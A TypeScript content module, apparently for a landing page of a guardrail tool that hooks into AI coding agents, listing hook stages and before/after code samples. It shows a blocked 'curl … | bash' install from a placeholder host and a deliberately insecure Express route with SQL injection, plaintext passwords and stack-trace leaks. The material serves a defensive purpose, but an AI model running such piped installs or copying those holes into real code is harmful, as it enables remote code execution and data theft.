import {
  POST_EDIT_CHECK_COUNT,
  SECURITY_PATTERN_COUNT,
} from "../constants/release.ts";
import { TOTAL_HOST_COUNT } from "./hosts.ts";

export type HookStageId = "pre-tool" | "post-edit" | "stop" | "context-git";

export type HookStage = {
  id: HookStageId;
  index: string;
  stageLabel: string;
  title: string;
  summary: string;
  payload: string;
  hosts: string;
};

export type PlatformPillar = {
  index: string;
  title: string;
  summary: string;
};

export type LadderStep = {
  step: string;
  question: string;
  action: string;
};

export type CodeLine = {
  num: number;
  text: string;
  issueId?: string;
};

export type CodeDiagnostic = {
  id: string;
  label: string;
  severity: "critical" | "verified";
  note: string;
};

export const HOOK_STAGES: readonly HookStage[] = [
  {
    id: "pre-tool",
    index: "01",
    stageLabel: "Pre-Tool",
    title: "Before a command runs",
    summary:
      "Blocks piped shell installs, hardcoded secrets, unverified clones, and redundant packages; prompts before destructive commands.",
    payload: "$ curl -fsSL https://unverified.example/setup.sh | bash",
    hosts: "Antigravity · Claude Code · Codex CLI · Cursor · OpenCode",
  },
  {
    id: "post-edit",
    index: "02",
    stageLabel: "Post-Edit",
    title: "Right after an edit",
    summary: `Checks new diff lines against ${POST_EDIT_CHECK_COUNT} code and UI rules plus ${SECURITY_PATTERN_COUNT} security patterns for SQLi, XSS, swallowed errors, and duplicate blocks.`,
    payload:
      "+ const sql = `SELECT * FROM users WHERE email = '${req.body.email}'`;\n+ try { db.run(sql); } catch (_err) { /* silent swallow */ }",
    hosts: "Antigravity · Claude Code · Codex CLI · Cursor",
  },
  {
    id: "stop",
    index: "03",
    stageLabel: "Completion",
    title: "Before a turn finishes",
    summary:
      "Holds completion until modified source files have a fresh passing test or build run, and blocks unrequested edits to sensitive files.",
    payload:
      "Edited: src/auth.ts, .github/workflows/ci.yml\nCheck:  Run tests or build after the final edit before finishing.",
    hosts: "Antigravity · Claude Code · Codex CLI · Cursor",
  },
  {
    id: "context-git",
    index: "04",
    stageLabel: "Context & Git",
    title: "Across long sessions and commits",
    summary:
      "Trims verbose shell output via ascx and adds an opt-in Git pre-commit check for staged secrets and duplicate code.",
    payload: "git commit -> blocked: staged .env.production and duplicate block",
    hosts: `Context wrapping (5 plugin editors) · Git fallback (All ${TOTAL_HOST_COUNT} editors)`,
  },
];

export const PLATFORM_PILLARS: readonly PlatformPillar[] = [
  {
    index: "01",
    title: "Out-of-repo defaults",
    summary:
      "Project profiles, allowlists, and caches stay outside shared repositories unless your team opts into committed overrides.",
  },
  {
    index: "02",
    title: "Context retention",
    summary:
      "Pinned project rules survive context compaction, and you can inspect exact line ranges of trimmed logs whenever needed.",
  },
  {
    index: "03",
    title: "Evidence-backed tuning",
    summary:
      "Provisional preferences expire automatically and stay one command away from undo, while repeatedly ignored advisory rules switch to silent logging.",
  },
];

export const DECISION_LADDER: readonly LadderStep[] = [
  {
    step: "01",
    question: "Does this need to be built at all?",
    action: "Reject speculative wrappers before creating files.",
  },
  {
    step: "02",
    question: "Does the codebase already have this?",
    action: "Search existing utilities, components, and tokens first; reuse them.",
  },
  {
    step: "03",
    question: "Does the stdlib or native platform cover it?",
    action: "Use native platform APIs unless a house component already exists.",
  },
  {
    step: "04",
    question: "Does an installed dependency solve it?",
    action: "Check package manifests before installing redundant libraries.",
  },
  {
    step: "05",
    question: "Can this be one straightforward function?",
    action: "Keep nesting shallow via early returns; skip shallow wrappers.",
  },
  {
    step: "06",
    question: "Only then: write the minimum code that works.",
    action: "Add rationale comments for non-obvious constraints and test edge paths.",
  },
];

export const WITHOUT_ASC_LINES: readonly CodeLine[] = [
  { num: 1, text: "app.post('/users', (req, res) => {", issueId: "no-auth" },
  { num: 2, text: "  const { name, email, password } = req.body;" },
  {
    num: 3,
    text: "  const query = `INSERT INTO users (name, email, password)",
    issueId: "sqli",
  },
  {
    num: 4,
    text: "                 VALUES ('${name}', '${email}', '${password}')`;",
    issueId: "plaintext",
  },
  { num: 5, text: "  db.run(query, (err) => {" },
  { num: 6, text: "    if (err) {" },
  {
    num: 7,
    text: "      res.status(500).json({ error: err.message, stack: err.stack });",
    issueId: "stack-leak",
  },
  { num: 8, text: "    } else {" },
  {
    num: 9,
    text: "      res.json({ name, email, password, message: 'User created' });",
    issueId: "plaintext",
  },
  { num: 10, text: "    }" },
  { num: 11, text: "  });" },
  { num: 12, text: "});" },
];

export const WITH_ASC_LINES: readonly CodeLine[] = [
  {
    num: 1,
    text: "app.post('/users', authenticate, async (req, res) => {",
    issueId: "auth-guard",
  },
  { num: 2, text: "  const { name, email, password } = req.body;" },
  { num: 3, text: "  if (!name || !email || !password) {", issueId: "input-val" },
  {
    num: 4,
    text: "    return res.status(400).json({ error: 'Missing required fields' });",
    issueId: "input-val",
  },
  { num: 5, text: "  }" },
  { num: 6, text: "  const hash = await bcrypt.hash(password, 12);", issueId: "bcrypt" },
  { num: 7, text: "  const stmt = db.prepare(", issueId: "parameterized" },
  {
    num: 8,
    text: "    'INSERT INTO users (name, email, password) VALUES (?, ?, ?)'",
    issueId: "parameterized",
  },
  { num: 9, text: "  );" },
  { num: 10, text: "  stmt.run(name, email, hash);" },
  { num: 11, text: "  res.status(201).json({ name, email });", issueId: "safe-dto" },
  { num: 12, text: "});" },
];

export const WITHOUT_DIAGNOSTICS: readonly CodeDiagnostic[] = [
  {
    id: "no-auth",
    label: "Missing Auth",
    severity: "critical",
    note: "Unauthenticated endpoint exposes user creation without middleware.",
  },
  {
    id: "sqli",
    label: "SQL Injection",
    severity: "critical",
    note: "Template string interpolation executes raw req.body values directly in SQL.",
  },
  {
    id: "plaintext",
    label: "Plaintext Secret",
    severity: "critical",
    note: "Stores raw password and echoes it back in the JSON response.",
  },
  {
    id: "stack-leak",
    label: "Stack Leak",
    severity: "critical",
    note: "Exposes internal error stack frames directly to the client.",
  },
];

export const WITH_DIAGNOSTICS: readonly CodeDiagnostic[] = [
  {
    id: "auth-guard",
    label: "Auth Middleware",
    severity: "verified",
    note: "Enforces authenticate middleware at the route boundary.",
  },
  {
    id: "input-val",
    label: "Fail-Fast Validation",
    severity: "verified",
    note: "Rejects missing fields early with status 400 and shallow nesting.",
  },
  {
    id: "bcrypt",
    label: "Password Hashing",
    severity: "verified",
    note: "Hashes credentials asynchronously with bcrypt before persistence.",
  },
  {
    id: "parameterized",
    label: "Prepared Statement",
    severity: "verified",
    note: "Uses bound parameters (?) to eliminate SQL injection.",
  },
  {
    id: "safe-dto",
    label: "Safe Response",
    severity: "verified",
    note: "Returns only non-sensitive fields ({ name, email }) with 201 status.",
  },
];
